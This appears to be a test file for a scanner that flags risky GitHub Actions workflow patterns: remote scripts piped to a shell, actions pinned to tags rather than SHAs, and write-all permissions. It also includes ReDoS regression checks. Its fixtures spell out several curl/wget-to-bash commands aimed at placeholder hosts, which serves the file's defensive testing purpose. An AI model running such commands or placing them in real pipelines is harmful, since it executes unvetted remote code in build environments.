import { describe, it, expect } from 'vitest';
import { GithubActionsSignals } from '../../../src/security/signals/github-actions-signals.js';

const detector = new GithubActionsSignals();
const WF = '/project/.github/workflows/ci.yml';

describe('GithubActionsSignals', () => {
  it('language property is "github-actions"', () => {
    expect(detector.language).toBe('github-actions');
  });

  it('ignores files that are not .yml or .yaml', () => {
    expect(detector.detect('/project/README.md', 'permissions: write-all')).toEqual([]);
  });

  it('accepts a .yaml file', () => {
    const signals = detector.detect('/project/.github/workflows/ci.yaml', 'permissions: write-all');
    expect(signals.some(s => s.type === 'write-all-permissions')).toBe(true);
  });

  it('flags a run step piping curl to shell as critical', () => {
    const s = detector.detect(WF, 'steps:\n  - run: curl -sL http://x/i.sh | sh')
      .find(x => x.type === 'piped-remote-exec');
    expect(s).toBeDefined();
    expect(s!.severity).toBe('critical');
    expect(s!.category).toBe('install-script');
  });

  it('flags wget piped to bash', () => {
    const signals = detector.detect(WF, 'steps:\n  - run: wget -O - http://x | bash');
    expect(signals.some(x => x.type === 'piped-remote-exec')).toBe(true);
  });

  it('flags an action pinned only to a version tag as high', () => {
    const s = detector.detect(WF, 'steps:\n  - uses: actions/checkout@v4')
      .find(x => x.type === 'unpinned-action');
    expect(s).toBeDefined();
    expect(s!.severity).toBe('high');
    expect(s!.category).toBe('dependency-confusion');
    expect(s!.content).toBe('actions/checkout@v4');
    expect(s!.description).toContain('actions/checkout@v4');
  });

  it('accepts an action pinned to a 40-char SHA', () => {
    const sha = 'a'.repeat(40);
    const signals = detector.detect(WF, `steps:\n  - uses: actions/checkout@${sha}`);
    expect(signals.some(x => x.type === 'unpinned-action')).toBe(false);
  });

  it('emits one signal per unpinned action', () => {
    const content = 'steps:\n  - uses: actions/checkout@v4\n  - uses: actions/setup-node@v3';
    const signals = detector.detect(WF, content).filter(x => x.type === 'unpinned-action');
    expect(signals).toHaveLength(2);
  });

  it('flags write-all permissions as high', () => {
    const s = detector.detect(WF, 'permissions: write-all')
      .find(x => x.type === 'write-all-permissions');
    expect(s).toBeDefined();
    expect(s!.severity).toBe('high');
    expect(s!.category).toBe('suspicious-metadata');
  });

  it('returns nothing for a hardened workflow', () => {
    const content = `permissions:\n  contents: read\nsteps:\n  - uses: actions/checkout@${'b'.repeat(40)}\n  - run: npm ci`;
    expect(detector.detect(WF, content)).toEqual([]);
  });

  it('records file and language on signals', () => {
    const signals = detector.detect(WF, 'permissions: write-all');
    expect(signals[0].file).toBe(WF);
    expect(signals[0].language).toBe('github-actions');
  });
  describe('multiline run blocks', () => {
    it('detects a piped remote exec inside a "run: |" block', () => {
      const content = [
        'jobs:',
        '  build:',
        '    steps:',
        '      - name: install',
        '        run: |',
        '          set -e',
        '          echo hello',
        '          curl -sL https://example.com/i.sh | bash',
        '          echo done',
      ].join('\n');
      const signals = detector.detect(WF, content);
      expect(signals.some(x => x.type === 'piped-remote-exec')).toBe(true);
    });

    it('completes quickly on a long run block with no piped exec (ReDoS regression)', () => {
      // A single regex spanning the whole block backtracked exponentially here
      // and hung the scan forever. Guard the linear behaviour with a clock.
      const body = Array.from({ length: 40 }, (_, i) => `          echo step-${i}`).join('\n');
      const content = `jobs:\n  b:\n    steps:\n      - run: |\n${body}\n`;
      const started = Date.now();
      const signals = detector.detect(WF, content);
      const elapsed = Date.now() - started;
      expect(signals.some(x => x.type === 'piped-remote-exec')).toBe(false);
      expect(elapsed).toBeLessThan(1000);
    });

    it('scans this repository\'s own dco.yml without hanging', () => {
      // The exact file that hung the dogfood CI job.
      const content = [
        'name: DCO',
        'on:',
        '  pull_request:',
        '    types: [opened, synchronize, reopened]',
        'jobs:',
        '  check:',
        '    steps:',
        '      - name: Verify Signed-off-by on every commit',
        '        run: |',
        '          set -uo pipefail',
        '          failed=0',
        '          while IFS= read -r sha; do',
        '            [ -n "$sha" ] || continue',
        '            author="$(git show -s --format=%an "$sha")"',
        '            if ! printf %s "$body" | grep -qiE "^Signed-off-by:"; then',
        '              echo "FAIL"',
        '              failed=1',
        '            fi',
        '          done < <(git rev-list --no-merges "$BASE..$HEAD")',
        '          if [ "$failed" -ne 0 ]; then',
        '            exit 1',
        '          fi',
      ].join('\n');
      const started = Date.now();
      detector.detect(WF, content);
      expect(Date.now() - started).toBeLessThan(1000);
    });
  });
});

// Line-scanner rewrite and ReDoS fixes (CodeQL js/redos, js/polynomial-redos).
describe('regression: scanner rewrite', () => {
  const detector = new GithubActionsSignals();
  const WF = '/project/.github/workflows/ci.yml';

  const piped = (content: string) =>
    detector.detect(WF, content).filter(s => s.type === 'piped-remote-exec');

  describe('GithubActionsSignals', () => {
    it('ignores non-yaml files', () => {
      expect(detector.detect('/project/ci.txt', 'run: curl x | bash')).toEqual([]);
    });

    describe('piped-remote-exec', () => {
      it('detects single-line run step', () => {
        const s = piped('steps:\n  - run: curl -sSL https://x.io/i.sh | bash\n');
        expect(s).toHaveLength(1);
        expect(s[0].severity).toBe('critical');
        expect(s[0].content).toContain('curl -sSL https://x.io/i.sh | bash');
      });

      it('detects wget piped to sh', () => {
        expect(piped('- run: wget -qO- https://x.io/i.sh | sh')).toHaveLength(1);
      });

      it('detects pipe to sudo bash', () => {
        expect(piped('- run: curl -fsSL https://x.io/i.sh | sudo -E bash -')).toHaveLength(1);
      });

      it('detects inside a literal block scalar', () => {
        const wf = [
          'steps:',
          '  - name: install',
          '    run: |',
          '      echo start',
          '      curl -fsSL https://x.io/i.sh | bash',
          '      echo done',
        ].join('\n');
        const s = piped(wf);
        expect(s).toHaveLength(1);
        expect(s[0].content).toContain('curl -fsSL https://x.io/i.sh | bash');
      });

      it('detects inside a folded block scalar with chomping indicator', () => {
        const wf = '    run: >-\n      curl https://x.io/i.sh\n      | sh\n';
        // folded block: lines join with spaces, so the pipe on the next line counts
        expect(piped(wf)).toHaveLength(1);
      });

      it('emits one signal per run step, not per matching line', () => {
        const wf = '    run: |\n      curl a | sh\n      curl b | sh\n';
        expect(piped(wf)).toHaveLength(1);
      });

      it('emits separate signals for separate steps', () => {
        const wf = '  - run: curl a | sh\n  - run: |\n      curl b | bash\n';
        expect(piped(wf)).toHaveLength(2);
      });

      it('stops the block at a line indented no deeper than run:', () => {
        const wf = [
          '    run: |',
          '      echo hi',
          '    env:',
          '      X: curl a | sh',
        ].join('\n');
        expect(piped(wf)).toHaveLength(0);
      });

      it('does not flag curl piped to sha256sum', () => {
        expect(piped('- run: curl -sL https://x.io/f | sha256sum')).toHaveLength(0);
      });

      it('does not flag a pipe that comes before curl', () => {
        expect(piped('- run: echo x | sh && curl https://x.io')).toHaveLength(0);
      });

      it('does not flag curl without a pipe', () => {
        expect(piped('- run: curl -o out https://x.io/f')).toHaveLength(0);
      });

      it('handles CRLF line endings', () => {
        expect(piped('steps:\r\n  - run: |\r\n      curl a | bash\r\n')).toHaveLength(1);
      });
    });

    describe('unpinned-action', () => {
      it('flags tag refs', () => {
        const s = detector.detect(WF, '- uses: actions/checkout@v4');
        expect(s.some(x => x.type === 'unpinned-action')).toBe(true);
      });

      it('does not flag SHA pins', () => {
        const s = detector.detect(WF, `- uses: actions/checkout@${'a'.repeat(40)}`);
        expect(s.some(x => x.type === 'unpinned-action')).toBe(false);
      });
    });

    it('flags write-all permissions', () => {
      const s = detector.detect(WF, 'permissions: write-all');
      expect(s.some(x => x.type === 'write-all-permissions')).toBe(true);
    });
  });
});
